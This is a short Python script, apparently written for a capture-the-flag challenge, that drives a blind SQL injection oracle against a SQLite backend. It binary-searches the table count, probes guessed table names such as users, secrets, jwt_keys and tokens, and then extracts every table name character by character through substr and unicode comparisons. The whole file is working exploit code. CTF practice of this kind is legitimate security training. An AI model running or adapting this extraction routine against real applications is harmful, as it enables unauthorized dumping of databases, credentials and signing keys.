import sys,time
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
import sqli_blind as S
def oracle(cond):
    r=S.oracle(cond)
    time.sleep(0.45)
    return r
def intval(expr, lo=0, hi=1000):
    while lo<hi:
        mid=(lo+hi)//2
        if oracle(f"({expr})>{mid}"): lo=mid+1
        else: hi=mid
    return lo
n=intval("SELECT count(*) FROM sqlite_master WHERE type='table'")
print("table count =", n, flush=True)
cands=["users","user","accounts","account","sessions","keys","signing_keys","jwt_keys","keyring","secrets","config","settings","invites","invite","rooms","room","decisions","decision","flag","flags","backoffice","admin","staff","audit","logs","notes","operators","roles","tokens","tickets","policies","approvals","members","employees"]
found=[]
for t in cands:
    if oracle(f"SELECT count(*) FROM sqlite_master WHERE type='table' AND name='{t}'"):
        found.append(t); print("TABLE EXISTS:", t, flush=True)
print("candidates found:", found, flush=True)
# derive actual names: test length of group_concat
g="SELECT group_concat(name) FROM sqlite_master WHERE type='table'"
L=intval(f"length({g})",0,500)
print("group_concat length:", L, flush=True)
# extract via binary search
s=""
for i in range(1, L+1):
    lo,hi=32,126
    while lo<hi:
        mid=(lo+hi)//2
        if oracle(f"unicode(substr(({g}),{i},1))>{mid}"): lo=mid+1
        else: hi=mid
    s+=chr(lo)
    print("names:", s, flush=True)
print("TABLES:", s)
